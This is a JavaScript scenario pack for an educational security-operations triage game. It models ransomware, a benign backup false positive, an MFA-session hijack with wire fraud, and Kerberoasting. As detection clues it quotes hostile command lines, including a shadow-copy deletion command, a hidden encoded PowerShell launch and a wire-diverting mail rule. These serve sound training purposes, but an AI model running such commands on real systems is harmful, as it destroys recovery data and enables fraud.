(function (root, factory) {
  const pack = factory()
  if (typeof module === 'object' && module.exports) module.exports = pack
  if (typeof window !== 'undefined') {
    window.OVERLOAD_PACKS = window.OVERLOAD_PACKS || {}
    window.OVERLOAD_PACKS[pack.meta.id] = pack
  }
})(typeof globalThis !== 'undefined' ? globalThis : this, function () {
  'use strict'

  const ROUTES = [
    'Close as False Positive (Documented)',
    'Isolate Endpoint / Mitigate & Monitor',
    'Escalate to Tier-2 IR / Forensics',
    'Emergency Kill-Switch & IR War Room',
    'CISO / Legal & Executive Breach'
  ]

  const pack = {
    meta: {
      id: 'soc-overload',
      version: '1.0.0',
      brand: 'ShiftOverload',
      title: 'SOC Overload',
      subtitle: '6 Live Alerts · Tier-1 / Tier-2 Defense',
      eyebrow: 'Security Operations Center  /  Live SIEM Queue',
      description: 'Six live security alerts. Keep one queue slot open. Contain real breaches, distinguish authorized look-alikes, and escalate via NIST SP 800-61 before the SIEM queue overflows.',
      certAlignment: 'CompTIA Security+ · CySA+ · MITRE ATT&CK® · NIST SP 800-61',
      disclaimer: 'Educational cybersecurity simulation only. All IOCs, IPs, domains, hosts, and payloads are fictional. Not affiliated with or endorsed by CompTIA®, MITRE®, or NIST®.',
      ctaLabel: 'Learn more about ShiftOverload & B2B Team Packs',
      ctaUrl: 'https://www.eduovisual.com/hospital-overload',
      waveform: 'traffic',
      coverUrl: 'media/cover.png',
      corridorUrl: 'media/soc-floor.png',
      ambientAudio: 'audio/soc-ambience.mp3'
    },
    voice: {
      leadFiles: {
        arrival: 'audio/lead-arrival.mp3',
        capacity: 'audio/lead-capacity.mp3',
        unsafe: 'audio/lead-unsafe.mp3',
        rescue: 'audio/lead-rescue.mp3',
        clear: 'audio/lead-clear.mp3',
        escalation: 'audio/lead-escalation.mp3'
      }
    },
    theme: {
      bg: '#04090f',
      panel: '#08131d',
      panelAlt: '#0d1d2b',
      accent: '#22d3ee',
      accent2: '#34d399',
      warn: '#fbbf24',
      danger: '#ff5d5d',
      edge: '#1e3a4e',
      text: '#ebf6fc',
      muted: '#8eb1c5',
      glow: 'rgba(34,211,238,0.28)'
    },
    terminology: {
      unitName: 'SOC Operations',
      slotSingular: 'Alert',
      slotPlural: 'alerts',
      slotCodePrefix: 'SLOT 0',
      emptySlotLabel: 'Clear',
      deskLabel: 'SOC Console',
      deskClearTitle: 'Queue clear',
      deskClearSub: 'Monitor incoming SIEM telemetry or pick another active alert.',
      arrivalSingular: 'alert',
      arrivalPlural: 'alerts',
      arrivalBadge: 'SIEM',
      nextButton: 'Ingest next alert',
      closedLabel: 'triaged safely',
      overloadTitle: 'SOC Queue Overload',
      overloadDesc: 'All 6 alert slots filled simultaneously. Contain active breaches and clear verified false positives before the SIEM queue overflows.',
      unsafeHandoffTitle: 'Unsafe handoff',
      unsafeHandoffDesc: 'The oncoming SOC shift inherited uncontained Critical breaches or unresolved escalations. Prioritize Critical alerts first.',
      safetyReviewTitle: 'Safety review',
      safetyReviewDesc: 'SOC Lead blocked a premature false-positive closure on an active security incident. Verify logs, network flows, and EDR before closing.',
      survivedTitle: 'Shift survived',
      survivedDesc: 'You kept the SOC queue open, avoided false-positive pitfalls, and escalated every incident cleanly per NIST SP 800-61.',
      priorityBadge: 'CRIT',
      assessBadge: 'Triage',
      fallingBadge: 'Escalating',
      rescueAction: 'Invoke IR Emergency Rescue',
      rescueState: 'Breach active',
      unsafeAction: 'Dismiss as False Positive (Premature Closure)',
      unsafeBlockedMsg: 'Premature closure blocked · SOC Lead incident review triggered.',
      unsafeWhy: 'Closing an active or unverified alert leaves attackers inside the environment for lateral movement, encryption, or exfiltration.',
      speakerLabel: 'SOC Lead',
      elapsedUnit: 's in queue',
      analyticsTitle: 'SOC Readiness Analytics',
      domainLabel: 'Performance by MITRE ATT&CK / Operational Domain',
      trapLabel: 'Most-missed triage, containment & escalation traps',
      rulesTitle: 'Keep one alert slot open'
    },
    levels: [
      { name: 'Night watch', duration: 270, slots: [0, 0, 32, 64, 94, 122, 148, 174, 198, 222], pace: 2.5 },
      { name: 'Breach surge', duration: 180, slots: [0, 0, 15, 31, 46, 61, 76, 90, 104, 118], pace: 1.65 },
      { name: 'Tier-1 shift', duration: 360, slots: [0, 48, 92, 134, 172, 206, 238, 268, 296, 322], pace: 3.8 },
      { name: 'Incident Cmd', duration: 300, slots: [0, 0, 27, 54, 80, 106, 131, 155, 179, 202], pace: 2.1 }
    ],
    steps: [
      { name: 'Contain', short: 'Contain', waitLabel: 'Executing containment' },
      { name: 'Root cause', short: 'Root Cause', waitLabel: 'Correlating telemetry', prompt: 'Identify primary root cause / attack vector' },
      { name: 'Remediate', short: 'Remediate', waitLabel: 'Applying remediation' },
      { name: 'Escalate', short: 'Escalate', waitLabel: 'Routing incident' }
    ],
    probes: [
      { id: 'siem', key: 'L', label: 'Logs' },
      { id: 'netflow', key: 'N', label: 'NetFlow' },
      { id: 'edr', key: 'E', label: 'EDR' }
    ],
    telemetry: {
      metrics: [
        { key: 'risk', label: 'RISK', unit: '', warnHigh: 75 },
        { key: 'eps', label: 'EPS', unit: '', warnHigh: 400 },
        { key: 'hosts', label: 'HOSTS', unit: '', warnHigh: 6 },
        { key: 'mbps', label: 'EGRESS', unit: ' Mb', warnHigh: 250 },
        { key: 'conf', label: 'CONF', unit: '%', warnLow: 70 }
      ]
    },
    routes: ROUTES,
    incidents: [
      // ── ID 0: Active Ransomware Staging (Critical) ──
      {
        id: 0,
        code: 'ALT-401',
        cardImage: 'media/card-0.png',
        exhibitImage: 'exhibits/ex-0.png',
        audioFiles: { arrival: 'audio/soc0-0.mp3', wait: 'audio/soc0-1.mp3', resolved: 'audio/soc0-2.mp3' },
        title: 'FIN-WS-044 · Ransomware',
        source: 'FIN-WS-044 · 10.24.18.44',
        chief: 'Shadow copies deleted · SMB burst',
        domain: 'Ransomware & Impact',
        severity: 2,
        hx: 'Endpoint WINWORD.EXE spawned hidden PowerShell that executed vssadmin.exe delete shadows /all /quiet, then began rapid SMB writes across 4 finance file shares with .lckd renames.',
        order: 'Network-isolate FIN-WS-044 via EDR + suspend compromised user AD token',
        result: 'Host quarantined at NIC level within 12s; SMB encryption halted at 4/19 mapped shares. EDR confirms unsigned lockbit-style payload dropped in %ProgramData%.',
        dx: 'Active ransomware execution with Volume Shadow Copy deletion (T1490)',
        tx: 'Preserve volatile RAM image + block C2 hash/IP across EDR/firewall + restore from offline immutable backups',
        why: 'Macro-spawned PowerShell running vssadmin delete shadows with unsigned SMB encryption is active ransomware: isolate immediately to stop spread, preserve volatile memory, and recover from offline immutable backups.',
        route: ROUTES[3],
        telemetryInit: { risk: 96, eps: 890, hosts: 4, mbps: 180, conf: 94 },
        telemetryTarget: { risk: 22, eps: 42, hosts: 1, mbps: 8, conf: 98 },
        probes: {
          siem: 'Event 4688: vssadmin.exe delete shadows /all /quiet; Event 5145: 4,120 write ops to \\\\FIN-SRV-02\\Payroll\\ in 18s; NO approved CAB ticket matches.',
          netflow: 'FIN-WS-044 (10.24.18.44) -> 10.24.10.20:445 (SMB 1.4 GB burst) + outbound TCP/443 beacon to 185.220.101.9 (newly registered 2d ago).',
          edr: 'Unsigned binary C:\\ProgramData\\svc_upd.exe spawned by powershell.exe -enc ...; injecting into lsass.exe; 680 files renamed to *.lckd.'
        },
        exhibit: {
          kind: 'edr_tree',
          title: 'EDR Process Tree · FIN-WS-044',
          meta: 'Host: FIN-WS-044 | User: CORP\\m.harper | No active CAB change window',
          tag: 'HIGH SEVERITY',
          badge: 'IOC: vssadmin delete shadows + 680 .lckd file renames -> SMB spread active',
          rows: [
            { depth: 0, proc: 'explorer.exe', pid: 'PID 2180', cmd: 'C:\\Windows\\explorer.exe (parent session)' },
            { depth: 1, proc: 'WINWORD.EXE', pid: 'PID 6412', cmd: 'Invoice_Q4_Revised.docm (macro enabled)' },
            { depth: 2, proc: 'powershell.exe', pid: 'PID 7894', cmd: '-nop -w hidden -enc JABjAD0ATgBlAHcA...', bad: true },
            { depth: 3, proc: 'vssadmin.exe', pid: 'PID 8102', cmd: 'delete shadows /all /quiet', bad: true },
            { depth: 3, proc: 'svc_upd.exe', pid: 'PID 8144', cmd: 'unsigned -> encrypting \\\\FIN-SRV-02\\Payroll\\*.lckd', bad: true }
          ],
          clues: [
            { x: 112, y: 182, w: 468, h: 32, label: 'T1490: Shadow copy wipe (no CAB)' },
            { x: 112, y: 222, w: 468, h: 32, label: 'Active SMB file encryption' }
          ]
        },
        traps: [
          [
            ['Email user asking if they opened an invoice attachment', 'Waiting on an email reply while vssadmin deletes backups allows full-domain encryption within minutes.'],
            ['Reboot FIN-WS-044 to stop the suspicious process', 'Rebooting destroys volatile encryption keys/RAM evidence and risks triggering persistence on startup.'],
            ['Delete svc_upd.exe manually and keep host online', 'Manual deletion without EDR network isolation leaves active SMB lateral movement and C2 beacons live.'],
            ['Run a quick Windows Defender scan before isolating', 'Scanning takes minutes while the binary encrypts thousands of finance records per second.'],
            ['Close ticket — scheduled backups use encryption too', 'Backup jobs are signed and linked to a CAB ticket; macro PowerShell + vssadmin wipe is classic ransomware.'],
            ['Block only the sender email domain in the mail gateway', 'Gateway blocking stops future emails but does nothing to halt live execution on FIN-WS-044.']
          ],
          [
            ['Authorized nightly encrypted Veeam backup job', 'Authorized backups never launch from WINWORD.EXE macros or run vssadmin delete shadows.'],
            ['Windows Update service indexing failure', 'Windows Update does not rename shared network documents to .lckd or beacon to external Tor exit nodes.'],
            ['Corrupted NTFS volume causing duplicate file writes', 'File corruption cannot inject into lsass.exe or spawn encoded PowerShell commands.'],
            ['Routine DLP full-disk encryption policy rollout', 'DLP/BitLocker never uses unsigned %ProgramData% executables or deletes VSS recovery points.'],
            ['Benign macro formatting error in Microsoft Word', 'Word formatting macros do not invoke vssadmin or open high-volume SMB write bursts.'],
            ['Accidental user drag-and-drop archive compression', 'Archive tools leave original permissions intact and do not beacon outbound to 185.220.101.9.']
          ],
          [
            ['Pay the ransom demand to recover files fastest', 'Paying ransom does not guarantee decryption, violates policy/OFAC checks, and funds criminal groups.'],
            ['Format and reimage immediately before IR capture', 'Wiping immediately destroys forensic artifacts, RAM keys, and initial-access timeline needed by IR.'],
            ['Restore backups over live domain before isolating peers', 'Restoring onto an infected network immediately re-encrypts the restored data.'],
            ['Re-enable the compromised user account with same password', 'Leaving harvested credentials active lets attackers pivot straight back via RDP/SMB.'],
            ['Simply whitelist *.lckd in SIEM to cut alert noise', 'Suppressing detection hides active mass encryption across enterprise file servers.'],
            ['Leave SMBv1/v2 open across workstations indefinitely', 'Unrestricted workstation-to-share SMB enables rapid ransomware worming.']
          ]
        ],
        variants: [
          ['ACCT-LAP-19 · Lockout Spike', 'ACCT-LAP-19 · 10.24.22.19', 'Hidden PS · shadow wipe · SMB', 'An accounting laptop opened Q4_Wire.docm, spawned hidden PowerShell to delete VSS shadow copies, and is writing encrypted files to \\\\FIN-SRV-02.'],
          ['PAYROLL-07 · File Rename Storm', 'PAYROLL-07 · 10.24.18.07', 'Mass .lckd renames on shares', 'Over 600 payroll files were renamed to .lckd in 20 seconds following an unsigned binary drop in ProgramData and vssadmin shadow deletion.']
        ],
        aliases: {
          order: ['Quarantine FIN-WS-044 immediately via EDR + disable user AD session'],
          dx: ['Ransomware staging and encryption with shadow copy wipe (MITRE T1490/T1486)'],
          tx: ['Capture memory/forensics + block IOCs enterprise-wide + rebuild from immutable backups']
        },
        curveball: {
          prompt: 'Second infected beacon just appeared on domain controller DC-02 using the same compromised service token!',
          action: 'Revoke KRBTGT/service tickets (double reset plan) & isolate DC-02 network segment',
          why: 'Domain-level persistence requires revoking Kerberos tickets and containing the compromised DC before rebuilding trust.',
          traps: [
            ['Ignore DC-02 because FIN-WS-044 is already isolated', 'An active beacon on a domain controller compromises the entire AD forest.'],
            ['Power off all network switches globally without IR approval', 'Unplanned global outage blinds IR visibility and disrupts recovery coordination.'],
            ['Only reset the user local Windows password on DC-02', 'Local passwords do not invalidate stolen Kerberos/AD tokens.']
          ]
        },
        comms: {
          arrival: 'Hey SOC! My screen just went red and locked up—every finance payroll file is turning into .lckd!',
          wait: 'Please hurry! It’s spreading through the shared payroll folder faster than I can pull the cable!',
          resolved: 'Network is cut and the war room’s active. Our offline backups are untouched—thank you!'
        },
        ref: {
          label: 'MITRE T1486 / T1490 · Data Encrypted for Impact',
          standard: 'NIST SP 800-61 Rev. 3 · Ransomware Containment Playbook',
          url: 'https://attack.mitre.org/techniques/T1490/'
        }
      },

      // ── ID 1: LOOK-ALIKE TWIN — Authorized Nightly Backup (Benign FP) ──
      {
        id: 1,
        code: 'ALT-402',
        cardImage: 'media/card-1.png',
        exhibitImage: 'exhibits/ex-1.png',
        audioFiles: { arrival: 'audio/soc1-0.mp3', wait: 'audio/soc1-1.mp3', resolved: 'audio/soc1-2.mp3' },
        title: 'FIN-SRV-09 · Bulk Encryption',
        source: 'FIN-SRV-09 · 10.24.10.09',
        chief: 'Large encrypted file writes · 02:00 UTC',
        domain: 'False-Positive Verification',
        severity: 0,
        hx: 'SIEM heuristic fired for "mass encrypted writes to network storage" on FIN-SRV-09 at 02:00 UTC. Before paging the IR war room, verify code signature, parent process, destination, and Change Advisory Board (CAB) schedule.',
        order: 'Check Change Advisory Board (CAB) ticket, binary signature & backup destination',
        result: 'Signed VeeamAgent.exe (valid DigiCert) running under svc_backup matches approved nightly job CAB-2026-418 to immutable vault 10.24.99.5. Zero shadow deletions or external IPs.',
        dx: 'Benign authorized nightly encrypted backup (False Positive)',
        tx: 'Tune SIEM allowlist narrowly by signed binary + source/destination + maintenance window & attach CAB ID',
        why: 'Always verify binary signatures, internal vault destinations, and approved CAB schedules before escalating mass-encryption alerts; document narrow exceptions so real ransomware (ALT-401) remains detected.',
        route: ROUTES[0],
        telemetryInit: { risk: 38, eps: 520, hosts: 1, mbps: 310, conf: 82 },
        telemetryTarget: { risk: 6, eps: 180, hosts: 1, mbps: 240, conf: 99 },
        probes: {
          siem: 'CAB-2026-418 APPROVED (01:45–03:30 UTC daily). Account: CORP\\svc_backup. Zero Event 4688 vssadmin/powershell hits. Repeats identically every night.',
          netflow: 'FIN-SRV-09 (10.24.10.09) -> Internal immutable vault 10.24.99.5:6162 (TCP internal RFC1918 only). Zero external egress.',
          edr: 'VeeamAgent.exe signed by "Veeam Software Group GmbH" (SHA-256 matches golden baseline). Writing .vbk encrypted backup chunks.'
        },
        exhibit: {
          kind: 'siem_log',
          title: 'SIEM Correlation · FIN-SRV-09 (02:00 UTC)',
          meta: 'Rule: Mass-Encrypted-Write-Heuristic | Look-alike check vs ALT-401',
          tag: 'VERIFY FIRST',
          badge: 'Verified: CAB-2026-418 · Signed VeeamAgent.exe · Internal vault only',
          rows: [
            { ts: '02:00:01', sev: 'INFO', msg: 'Job started: Nightly_Finance_Vault (CAB-2026-418 APPROVED)' },
            { ts: '02:00:04', sev: 'OK', msg: 'Binary verified: VeeamAgent.exe (Valid Sig: Veeam Software)' },
            { ts: '02:00:12', sev: 'WARN', msg: 'Heuristic triggered: 4.8 GB encrypted .vbk writes in 10s' },
            { ts: '02:00:15', sev: 'OK', msg: 'Dst: 10.24.99.5:6162 (Internal Immutable Backup Repo)' },
            { ts: '02:00:19', sev: 'INFO', msg: 'Shadow copy check: VSS snapshot CREATED (NOT deleted)' },
            { ts: '02:00:22', sev: 'OK', msg: 'No Office macros, no PowerShell, no external C2 egress' }
          ],
          clues: [
            { x: 12, y: 88, w: 576, h: 23, label: 'Signed backup binary (valid cert)' },
            { x: 12, y: 144, w: 576, h: 23, label: 'Internal immutable vault only' }
          ]
        },
        traps: [
          [
            ['Immediately isolate FIN-SRV-09 and trigger global kill-switch', 'Blindly isolating an approved production backup server breaks RPO/RTO compliance and creates alert-fatigue outages.'],
            ['Wake the CISO and declare an executive data breach', 'Escalating a verified CAB-approved backup wastes executive response bandwidth during real crises.'],
            ['Kill VeeamAgent.exe without checking CAB approvals', 'Terminating an active backup leaves corrupt restore points and violates SLA recovery windows.'],
            ['Disable the svc_backup domain account immediately', 'Disabling the service account breaks all enterprise backups across the data center.'],
            ['Close ticket blindly without checking signature or CAB ID', 'Never close a mass-encryption alert without verifying binary signature, destination, and change ticket.'],
            ['Block internal subnet 10.24.99.0/24 on core firewall', 'Blocking the backup repository disconnects every server from immutable recovery storage.']
          ],
          [
            ['Active ransomware encrypting finance shares (ALT-401)', 'Unlike ALT-401, this runs a valid signed VeeamAgent.exe to an internal vault with zero VSS deletion.'],
            ['Insider bulk exfiltration to an external cloud bucket', 'Traffic stays strictly inside RFC1918 (10.24.99.5:6162) with zero public egress.'],
            ['Zero-day supply chain malware disguised as backups', 'File hash and Authenticode signature match the golden Veeam Software Group certificate.'],
            ['DNS tunneling over port 6162 to foreign C2', 'Port 6162 carries standard internal Veeam transport traffic with valid TLS certificate.'],
            ['Credential stuffing against service account svc_backup', 'No failed authentication events or anomalous logon IPs appear in SIEM logs.'],
            ['Unauthorized shadow-copy wiping campaign', 'Logs explicitly confirm a VSS snapshot was CREATED, never deleted.']
          ],
          [
            ['Disable the entire ransomware detection rule globally', 'Broadly disabling the rule blinds the SOC to real attacks like ALT-401.'],
            ['Ignore CAB documentation and leave alert open', 'Un-documented closures fail SOC 2 / ISO 27001 audit traceability.'],
            ['Add wildcard allowlist for all *.exe under C:\\ProgramData', 'Allowlisting ProgramData lets real ransomware bypass EDR completely.'],
            ['Reimage FIN-SRV-09 during business hours', 'Reimaging a healthy backup server destroys availability for no security benefit.'],
            ['Escalate to legal counsel for breach notification', 'No unauthorized disclosure or compromise occurred; legal breach notice is inappropriate.'],
            ['Grant svc_backup interactive Domain Admin logon rights', 'Expanding backup privileges violates least-privilege best practices.']
          ]
        ],
        variants: [
          ['SQL-BKP-03 · High Write Alert', 'SQL-BKP-03 · 10.24.10.13', 'Encrypted .vbk burst · 02:05 UTC', 'Heuristic fired on heavy encrypted disk writes at 02:05 UTC. Logs show a signed Veeam backup job to the internal vault under approved ticket CAB-2026-418.'],
          ['FILE-VAULT-01 · Crypto Heuristic', 'FILE-VAULT-01 · 10.24.10.21', 'Mass encrypted chunk writes', 'High-entropy writes triggered ransomware detection during the nightly maintenance window; binary signature, destination, and CAB approval must be checked first.']
        ],
        aliases: {
          order: ['Correlate CAB change calendar, binary signature, and target vault IP'],
          dx: ['False positive — approved nightly encrypted backup (CAB-2026-418)'],
          tx: ['Create scoped tuning exception (hash + dst + window) and log CAB-2026-418']
        },
        curveball: {
          prompt: 'SOC audit asks how you will prevent this same backup rule from hiding a real attacker abusing Veeam later.',
          action: 'Scope exception strictly to golden hash, svc_backup, internal vault IP, AND alert on vssadmin deletion',
          why: 'Narrowly scoped detection exceptions preserve signal for living-off-the-land abuse while reducing alert fatigue.',
          traps: [
            ['Suppress all alerts originating from FIN-SRV-09 permanently', 'Host-wide suppression blinds defenders if FIN-SRV-09 is actually compromised later.'],
            ['Disable all encrypted-write analytics during nights and weekends', 'Attackers intentionally strike during nights and weekends.'],
            ['Remove backup logs from SIEM ingestion to save license cost', 'Dropping backup telemetry destroys audit and ransomware forensics capability.']
          ]
        },
        comms: {
          arrival: 'Ops here. That encryption spike on FIN-SRV-09 looks like our 02:00 AM nightly Veeam backup—check the change ticket.',
          wait: 'Still waiting on the change calendar check before anyone shuts down the backup vault.',
          resolved: 'Confirmed—signed Veeam job under CAB-2026-418. Good eye checking before paging the war room.'
        },
        ref: {
          label: 'NIST SP 800-61 · Alert Triage & Tuning Hygiene',
          standard: 'Verify binary signature, CAB window & internal destination before closing OR escalating',
          url: 'https://csrc.nist.gov/publications/detail/sp/800-61/rev-3/final'
        }
      },

      // ── ID 2: CFO AiTM MFA Hijack & BEC (Critical) ──
      {
        id: 2,
        code: 'ALT-403',
        cardImage: 'media/card-2.png',
        exhibitImage: 'exhibits/ex-2.png',
        audioFiles: { arrival: 'audio/soc2-0.mp3', wait: 'audio/soc2-1.mp3', resolved: 'audio/soc2-2.mp3' },
        title: 'CFO Account · Impossible Travel',
        source: 'cfo@corp.example · Entra ID',
        chief: 'MFA hijack · hidden wire rule',
        domain: 'Identity & Cloud / BEC',
        severity: 2,
        hx: 'Impossible travel alert: CFO authenticated from Chicago at 14:02 UTC and then 9 minutes later from Lagos/Frankfurt proxy (ASN 212238) via an Adversary-in-the-Middle (AiTM) token relay. An inbox rule auto-moving "wire / invoice" emails to RSS Feeds was just created.',
        order: 'Revoke all active OAuth/refresh sessions + reset CFO password & re-enroll phishing-resistant MFA',
        result: 'Refresh tokens revoked globally. Audit reveals 2 outbound draft replies changing vendor ACH routing numbers to an offshore account for a $420,000 pending wire.',
        dx: 'Adversary-in-the-Middle (AiTM) MFA session hijack & Business Email Compromise',
        tx: 'Remove malicious inbox forwarding rule + freeze pending vendor wire + deploy FIDO2/passkey Conditional Access',
        why: 'AiTM proxies steal valid session cookies bypassing legacy TOTP/SMS MFA. Password resets alone leave sessions alive — revoke all refresh tokens, kill rogue mail rules, hold fraudulent wires, and move to FIDO2.',
        route: ROUTES[4],
        telemetryInit: { risk: 94, eps: 240, hosts: 1, mbps: 64, conf: 91 },
        telemetryTarget: { risk: 14, eps: 18, hosts: 1, mbps: 4, conf: 99 },
        probes: {
          siem: 'Entra ID: SessionID reuse across 198.51.100.14 (Chicago) -> 185.107.56.22 (9 min gap). New-InboxRule "Move wire/ACH to RSS Feeds + Mark Read".',
          netflow: 'Proxy link clicked 14:01 UTC: login-m365-verify[.]top (TLS cert issued 18h ago) relaying Microsoft session cookies.',
          edr: 'CFO laptop clean locally (no malware binary) — pure cloud identity/session cookie theft bypassing legacy TOTP MFA.'
        },
        exhibit: {
          kind: 'email_headers',
          title: 'Entra ID & Exchange Audit · cfo@corp.example',
          meta: 'Impossible Travel: 9 min Chicago -> Foreign VPS Proxy | Inbox Rule Created',
          tag: 'BEC ACTIVE',
          badge: 'Vendor ACH wire redirect ($420k) discovered in Drafts/RSS rule',
          auth: [
            { key: 'SPF', status: 'FAIL' },
            { key: 'DKIM', status: 'FAIL' },
            { key: 'DMARC', status: 'NONE' },
            { key: 'TOKEN', status: 'HIJACK' }
          ],
          rows: [
            { k: 'Lure Domain', v: 'login-m365-verify[.]top (AiTM reverse proxy)', bad: true },
            { k: 'Legit Login', v: '14:02 UTC · 198.51.100.14 (Chicago, Managed MacBook)' },
            { k: 'Hijack Login', v: '14:11 UTC · 185.107.56.22 (Bulletproof VPS, Linux UA)', bad: true },
            { k: 'Inbox Rule', v: 'IF subject CONTAINS "wire|ACH|invoice" -> RSS Feeds', bad: true },
            { k: 'Pending Wire', v: '$420,000 vendor payout routing changed 14:16 UTC', bad: true },
            { k: 'MFA Type', v: 'Legacy SMS/TOTP bypassed via stolen session cookie' }
          ],
          clues: [
            { x: 12, y: 148, w: 576, h: 23, label: 'Impossible travel (9m)' },
            { x: 12, y: 176, w: 576, h: 23, label: 'Hidden wire rule' }
          ]
        },
        traps: [
          [
            ['Only change the CFO password without revoking refresh tokens', 'Existing stolen OAuth/session cookies stay valid even after a password reset unless explicitly revoked.'],
            ['Ignore impossible travel because the CFO uses a VPN sometimes', 'A Linux user-agent + hidden RSS wire rule proves active account takeover, not benign VPN routing.'],
            ['Send a Slack message to the compromised mailbox asking for confirmation', 'Messaging a hijacked account tips off the attacker to accelerate the wire fraud.'],
            ['Reimage the CFO MacBook and leave the cloud mailbox active', 'The laptop is clean; the attacker lives inside the cloud tenant via stolen session tokens.'],
            ['Turn off MFA temporarily while troubleshooting sign-in logs', 'Disabling MFA lowers account defenses further during an active takeover.'],
            ['Delete the phishing lure email without revoking tokens', 'Removing the email does not kill the attacker session already logged into Exchange.']
          ],
          [
            ['Routine executive travel on an approved corporate VPN', 'Corporate VPNs do not trigger new hidden Exchange rules redirecting wire/ACH messages.'],
            ['Misconfigured Outlook mobile sync client', 'Outlook mobile does not authenticate through login-m365-verify[.]top.'],
            ['Local BIOS rootkit infecting CFO workstation', 'EDR verified the MacBook is clean; compromise is purely cloud session-cookie theft.'],
            ['ISP IP geolocation database error', 'Geo error cannot explain the malicious RSS inbox rule or altered ACH drafts.'],
            ['Standard phishing attempt with zero account access', 'Active session reuse and outbound vendor drafts confirm successful compromise.'],
            ['Duplicate calendar invitation sync bug', 'Calendar sync never modifies mail routing rules or targets pending wire instructions.']
          ],
          [
            ['Re-enable SMS OTP and consider MFA hardened', 'Legacy SMS/TOTP is trivially bypassed by AiTM proxies; deploy FIDO2/passkeys and token protection.'],
            ['Let the $420,000 wire proceed and reconcile next week', 'Once settled, fraudulent international ACH/wires are extremely hard to claw back.'],
            ['Only delete the RSS rule and skip executive/legal escalation', 'Confirmed BEC involving $420k wire fraud requires CISO, Legal, AP, and bank fraud notification.'],
            ['Block only the single attacker VPS IP address', 'BEC crews rotate VPS proxies rapidly; Conditional Access & FIDO2 fix the root gap.'],
            ['Keep DMARC on p=none indefinitely', 'p=none only monitors without rejecting spoofed executive mail.'],
            ['Archive the audit log without notifying AP or vendor', 'The target vendor must be warned out-of-band so they do not trust spoofed replies.']
          ]
        ],
        variants: [
          ['VP Finance · Session Replay', 'vp-fin@corp.example · Entra ID', 'Token stolen · ACH rule added', 'VP of Finance authenticated through a spoofed SharePoint login page, reusing the MFA session cookie from a foreign VPS 7 minutes later and hiding "payment" replies.'],
          ['Controller · Hidden Mail Rule', 'ctrl@corp.example · M365', 'BEC rule diverting invoices', 'Impossible travel alert paired with a new Exchange rule forwarding invoice threads to Deleted Items and editing vendor bank details.']
        ],
        aliases: {
          order: ['Kill all active cloud sessions/tokens + force password reset and MFA re-registration'],
          dx: ['AiTM phishing session-cookie theft leading to Business Email Compromise'],
          tx: ['Delete rogue mail rules + hold $420k wire + enforce FIDO2 phishing-resistant MFA']
        },
        curveball: {
          prompt: 'Finance confirms the vendor actually received an email from the spoofed domain asking to update routing info!',
          action: 'Place out-of-band phone hold with AP/vendor bank & push DMARC p=reject + incident legal notice',
          why: 'Verifying payment changes out-of-band stops the fraudulent transfer while Legal/CISO handle external exposure.',
          traps: [
            ['Reply from the CFO mailbox telling the vendor to ignore it', 'Re-uses a compromised channel without out-of-band verification.'],
            ['Wait until Monday morning to contact the bank fraud desk', 'Wire recovery windows close in hours, not days.'],
            ['Pay the new bank details half now to stay on schedule', 'Never wire funds to unverified routing numbers.']
          ]
        },
        comms: {
          arrival: 'This is the CFO. I clicked a SharePoint login link ten minutes ago and now drafts are redirecting vendor wires!',
          wait: 'Wait—there’s a $420,000 ACH draft sitting in my mailbox right now!',
          resolved: 'Sessions killed, bank wire frozen, and legal is notified. You just saved us nearly half a million.'
        },
        ref: {
          label: 'MITRE T1539 / T1114 · Steal Web Session Cookie & BEC',
          standard: 'CISA Phishing-Resistant MFA (FIDO2) & FBI IC3 BEC Response',
          url: 'https://attack.mitre.org/techniques/T1539/'
        }
      },

      // ── ID 3: Active Kerberoasting (Critical) ──
      {
        id: 3,
        code: 'ALT-404',
        cardImage: 'media/card-3.png',
        exhibitImage: 'exhibits/ex-3.png',
        audioFiles: { arrival: 'audio/soc3-0.mp3', wait: 'audio/soc3-1.mp3', resolved: 'audio/soc3-2.mp3' },
        title: 'DC-01 · Kerberoasting Burst',
        source: 'WS-ENG-112 -> DC-01',
        chief: '47 RC4 Event 4769 tickets in 9s',
        domain: 'Identity & Active Directory',
        severity: 2,
        hx: 'Domain Controller DC-01 logged 47 Kerberos TGS requests (Event 4769) using downgraded RC4-HMAC encryption (0x17) for high-privilege SPNs within 9 seconds from a single developer workstation.',
        order: 'Isolate WS-ENG-112 + alert AD team to capture compromised host identity & SPN list',
        result: 'Workstation isolated. Targeted SPNs include svc_sql_prod (Domain Admin member with 10-char password not rotated since 2021).',
        dx: 'Active Kerberoasting (T1558.003) harvesting RC4 service tickets for offline cracking',
        tx: 'Rotate targeted SPN passwords (25+ chars / gMSA) + enforce AES-only Kerberos + remove DA from service accounts',
        why: 'Bulk RC4 (0x17) Event 4769 requests reveal SPN ticket harvesting for silent offline cracking. Isolate the requester, rotate exposed SPN passwords to gMSA/25+ chars, enforce AES-256, and strip Domain Admin.',
        route: ROUTES[2],
        telemetryInit: { risk: 89, eps: 640, hosts: 2, mbps: 45, conf: 92 },
        telemetryTarget: { risk: 18, eps: 35, hosts: 1, mbps: 5, conf: 98 },
        probes: {
          siem: 'DC-01 Security Log: 47x Event ID 4769 | Ticket Encryption Type: 0x17 (RC4-HMAC) | Ticket Options: 0x40810000 | Targets: MSSQLSvc/*, HTTP/erp.',
          netflow: 'WS-ENG-112 (10.24.40.112) -> DC-01 (10.24.1.10:88 Kerberos) burst; zero authorized pentest ticket matching this IP.',
          edr: 'Rubeus-like reflection loaded into memory inside powershell.exe PID 5092 requesting all SPN tickets.'
        },
        exhibit: {
          kind: 'siem_log',
          title: 'Windows Security Log · DC-01 (Event 4769)',
          meta: 'Source: 10.24.40.112 (WS-ENG-112) | 47 TGS requests in 9 seconds',
          tag: 'AD ATTACK',
          badge: 'RC4 downgrade (0x17) targeting svc_sql_prod (Domain Admin member)',
          rows: [
            { ts: '16:12:04', sev: 'WARN', msg: '4769 TGS | SPN: MSSQLSvc/sql01 | Enc: 0x17 (RC4) | WS-ENG-112' },
            { ts: '16:12:05', sev: 'CRIT', msg: '4769 TGS | SPN: MSSQLSvc/prod | Enc: 0x17 (RC4) | svc_sql_prod' },
            { ts: '16:12:07', sev: 'CRIT', msg: '4769 TGS | SPN: HTTP/erp-admin | Enc: 0x17 (RC4) | svc_erp' },
            { ts: '16:12:09', sev: 'WARN', msg: '4769 TGS | 44 additional SPNs enumerated in < 9 seconds' },
            { ts: '16:12:12', sev: 'CRIT', msg: 'Privileged flag: svc_sql_prod is member of Domain Admins!' },
            { ts: '16:12:13', sev: 'INFO', msg: 'CAB / Red-Team ROE check: NO active test authorized' }
          ],
          clues: [
